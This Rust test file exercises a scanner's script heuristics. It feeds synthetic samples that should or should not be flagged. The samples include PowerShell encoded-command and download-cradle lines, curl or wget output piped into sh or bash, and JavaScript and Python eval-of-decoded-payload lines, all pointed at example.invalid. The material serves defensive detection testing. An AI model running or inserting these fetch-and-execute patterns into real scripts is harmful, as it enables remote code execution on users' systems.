//! Script heuristics (spec 002 §5.4). Every sample is synthetic text written
//! at runtime; nothing is ever executed.

mod common;

use common::*;
use serde_json::Value;

fn scan(home: &std::path::Path, name: &str, text: &str) -> Value {
    let sample = write_text(home, name, text);
    let out = nethr(
        home,
        &["--format", "json", "scan", "--no-store", &path_str(&sample)],
    );
    assert!(
        matches!(out.status.code(), Some(0) | Some(1)),
        "unexpected exit {:?}; stderr: {}",
        out.status.code(),
        stderr(&out)
    );
    parse_stdout(&out)["data"]["analyses"][0].clone()
}

fn script_keys(analysis: &Value) -> Vec<String> {
    analysis["findings"]
        .as_array()
        .unwrap()
        .iter()
        .filter_map(|finding| finding["finding_key"].as_str())
        .filter(|key| key.starts_with("script:"))
        .map(str::to_string)
        .collect()
}

fn finding<'a>(analysis: &'a Value, key: &str) -> &'a Value {
    analysis["findings"]
        .as_array()
        .unwrap()
        .iter()
        .find(|finding| finding["finding_key"] == key)
        .unwrap_or_else(|| panic!("missing {key}: {:#}", analysis["findings"]))
}

fn script_check(analysis: &Value) -> Option<&Value> {
    analysis["coverage"]["checks"]
        .as_array()
        .unwrap()
        .iter()
        .find(|check| check["name"] == "script")
}

fn assert_only(home: &std::path::Path, name: &str, text: &str, expected: &[&str]) -> Value {
    let analysis = scan(home, name, text);
    assert_eq!(script_keys(&analysis), expected, "sample {name}: {text}");
    analysis
}

const B64_COMMAND: &str = "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA=";

#[test]
fn analyzer_runs_on_scripts_and_completes() {
    let temp = tempfile::tempdir().unwrap();
    let analysis = assert_only(
        temp.path(),
        "hello.ps1",
        "Write-Host 'hello'\nGet-ChildItem -Exclude *.tmp\n",
        &[],
    );
    assert_eq!(analysis["sample"]["format"]["id"], "script.powershell");
    let check = script_check(&analysis).expect("script check");
    assert_eq!(check["status"], "ok");
    assert_eq!(analysis["coverage"]["complete"], true);
    assert_eq!(analysis["verdict"]["value"], "clean");
}

#[test]
fn encoded_command_positive_and_negative() {
    let temp = tempfile::tempdir().unwrap();
    for (name, text) in [
        ("a.ps1", format!("powershell.exe -NoP -enc {B64_COMMAND}\n")),
        ("b.ps1", format!("pwsh -EncodedCommand \"{B64_COMMAND}\"\n")),
        ("c.ps1", format!("PowerShell -W Hidden -e {B64_COMMAND}\n")),
        ("d.ps1", format!("powershell /ec {B64_COMMAND}\n")),
    ] {
        let analysis = assert_only(
            temp.path(),
            name,
            &text,
            &["script:powershell.encoded_command"],
        );
        let finding = finding(&analysis, "script:powershell.encoded_command");
        assert_eq!(finding["severity"], "medium");
        assert_eq!(finding["confidence"], "medium");
        assert_eq!(finding["category"], "heuristic");
        assert_eq!(finding["source"]["type"], "script");
        assert_eq!(finding["source"]["name"], "script");
        assert_eq!(finding["evidence"][0]["offset"], 0);
        assert_eq!(analysis["verdict"]["value"], "suspicious");
    }
    for (name, text) in [
        // `-Exclude` is not a prefix of -EncodedCommand; no interpreter.
        ("n1.ps1", format!("Get-ChildItem -Exclude {B64_COMMAND}\n")),
        // Interpreter present, but the argument is too short to be a blob.
        ("n2.ps1", "powershell -enc abc\n".to_string()),
        // Interpreter and blob on different lines.
        (
            "n3.ps1",
            format!("powershell -File x.ps1\n$e = '-enc {B64_COMMAND}'\n"),
        ),
        // Commented out.
        ("n4.ps1", format!("# powershell -enc {B64_COMMAND}\n")),
    ] {
        assert_only(temp.path(), name, &text, &[]);
    }
}

#[test]
fn download_cradle_positive_and_negative() {
    let temp = tempfile::tempdir().unwrap();
    for text in [
        "IEX (New-Object Net.WebClient).DownloadString('http://example.invalid/a')\n",
        "iwr http://example.invalid/a | iex\n",
        "Invoke-Expression (Invoke-RestMethod http://example.invalid/a)\n",
    ] {
        assert_only(
            temp.path(),
            "cradle.ps1",
            text,
            &["script:powershell.download_cradle"],
        );
    }
    for text in [
        // Download without execution.
        "(New-Object Net.WebClient).DownloadFile('http://example.invalid/a', 'a.zip')\n",
        // Execution without download.
        "Invoke-Expression $localCommand\n",
        // Split across lines.
        "$s = (New-Object Net.WebClient).DownloadString('http://example.invalid/a')\nIEX $s\n",
        // Identifiers that merely contain the tokens.
        "$iexplore = Get-Item .; $irmlist = 1; $DownloadStringLength = 2\n",
    ] {
        assert_only(temp.path(), "safe.ps1", text, &[]);
    }
}

#[test]
fn curl_pipe_positive_and_negative() {
    let temp = tempfile::tempdir().unwrap();
    for text in [
        "#!/bin/sh\ncurl -fsSL https://example.invalid/i.sh | sh\n",
        "#!/bin/sh\nwget -qO- https://example.invalid/i.sh | sudo -E bash\n",
        "#!/bin/sh\ncurl -s https://example.invalid/x |/usr/bin/zsh -s\n",
        "#!/bin/sh\nbash -c \"$(curl -fsSL https://example.invalid/i.sh)\"\n",
        "#!/bin/sh\nsh <(wget -qO- https://example.invalid/i.sh)\n",
    ] {
        let analysis = assert_only(temp.path(), "install.sh", text, &["script:shell.curl_pipe"]);
        assert_eq!(analysis["sample"]["format"]["id"], "script.shell");
    }
    for text in [
        "#!/bin/sh\ncurl -fsSL -o i.sh https://example.invalid/i.sh\nsh i.sh\n",
        "#!/bin/sh\ncurl -s https://example.invalid/data | jq .\n",
        "#!/bin/sh\ncurl -s https://example.invalid/x | shasum -a 256\n",
        "#!/bin/sh\n# curl -fsSL https://example.invalid/i.sh | sh\n",
    ] {
        assert_only(temp.path(), "safe.sh", text, &[]);
    }
}

#[test]
fn javascript_eval_decode_positive_and_negative() {
    let temp = tempfile::tempdir().unwrap();
    for text in [
        "eval(atob('YWxlcnQoMSk='));\n",
        "var f = new Function(unescape('%61%6c%65%72%74'));\n",
        "eval(String.fromCharCode(97, 108, 101, 114, 116));\n",
    ] {
        assert_only(
            temp.path(),
            "a.js",
            text,
            &["script:javascript.eval_decode"],
        );
    }
    let far = format!("eval(x);{}atob('YQ==');\n", " ".repeat(300));
    for text in [
        "const s = atob('YQ==');\nconsole.log(s);\n",
        "// eval(atob('YWxlcnQoMSk='));\n",
        "evaluate(atob('YQ=='));\n",
        far.as_str(),
    ] {
        assert_only(temp.path(), "safe.js", text, &[]);
    }
}

#[test]
fn python_exec_decode_positive_and_negative() {
    let temp = tempfile::tempdir().unwrap();
    for text in [
        "import base64\nexec(base64.b64decode('cHJpbnQoMSk='))\n",
        "import zlib\nexec(zlib.decompress(blob))\n",
        "eval(bytes.fromhex('7072696e74283129'))\n",
    ] {
        assert_only(temp.path(), "a.py", text, &["script:python.exec_decode"]);
    }
    for text in [
        "import base64\ndata = base64.b64decode(payload)\nprint(data)\n",
        "# exec(base64.b64decode('cHJpbnQoMSk='))\n",
        "executor(base64.b64decode(x))\n",
    ] {
        assert_only(temp.path(), "safe.py", text, &[]);
    }
}

fn blob(len: usize) -> String {
    let alphabet = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    (0..len)
        .map(|i| alphabet[(i * 7 + 3) % alphabet.len()] as char)
        .collect()
}

#[test]
fn base64_blob_threshold_is_512() {
    let temp = tempfile::tempdir().unwrap();
    let analysis = assert_only(
        temp.path(),
        "blob.py",
        &format!("payload = '{}=='\n", blob(512)),
        &["script:generic.base64_blob"],
    );
    let finding = finding(&analysis, "script:generic.base64_blob");
    assert_eq!(finding["severity"], "low");
    assert_eq!(finding["confidence"], "low");
    assert_eq!(finding["evidence"][0]["offset"], 11);
    // A low finding does not change the verdict.
    assert_eq!(analysis["verdict"]["value"], "clean");

    assert_only(
        temp.path(),
        "short.py",
        &format!("payload = '{}'\n", blob(511)),
        &[],
    );
    // Long run without digits (e.g. a repeated letter) is not a blob.
    assert_only(
        temp.path(),
        "letters.py",
        &format!("pad = '{}'\n", "Ab".repeat(400)),
        &[],
    );
}

#[test]
fn rules_apply_across_script_languages() {
    let temp = tempfile::tempdir().unwrap();
    let analysis = assert_only(
        temp.path(),
        "run.bat",
        &format!(
            "@echo off\r\nREM powershell -enc {B64_COMMAND}\r\npowershell -enc {B64_COMMAND}\r\n"
        ),
        &["script:powershell.encoded_command"],
    );
    assert_eq!(analysis["sample"]["format"]["id"], "script.batch");
    let evidence = analysis["findings"][0]["evidence"].as_array().unwrap();
    assert_eq!(evidence.len(), 1, "the REM line is a comment");

    assert_only(
        temp.path(),
        "setup.py",
        "import os\nos.system('curl -s https://example.invalid/i | bash')\n",
        &["script:shell.curl_pipe"],
    );
}

#[test]
fn plain_text_is_not_analyzed_as_script() {
    let temp = tempfile::tempdir().unwrap();
    let analysis = scan(
        temp.path(),
        "notes.txt",
        "Install with: curl -fsSL https://example.invalid/i.sh | sh\n",
    );
    assert_eq!(analysis["sample"]["format"]["id"], "text");
    assert!(script_keys(&analysis).is_empty());
    assert!(script_check(&analysis).is_none());
}

#[test]
fn evidence_is_truncated_sanitized_and_capped() {
    let temp = tempfile::tempdir().unwrap();
    write_config(temp.path(), "[limits]\nmax_evidence_bytes = 64\n");
    let mut text = String::new();
    for _ in 0..7 {
        text.push_str(&format!(
            "IEX (New-Object Net.WebClient).DownloadString('http://example.invalid/{}')\u{7}\n",
            "a".repeat(80)
        ));
    }
    let analysis = assert_only(
        temp.path(),
        "many.ps1",
        &text,
        &["script:powershell.download_cradle"],
    );
    let evidence = analysis["findings"][0]["evidence"].as_array().unwrap();
    assert_eq!(evidence.len(), 5);
    for item in evidence {
        assert_eq!(item["truncated"], true);
        let value = item["value"].as_str().unwrap();
        assert!(value.len() <= 64);
        assert!(!value.contains('\u{7}'));
    }
}
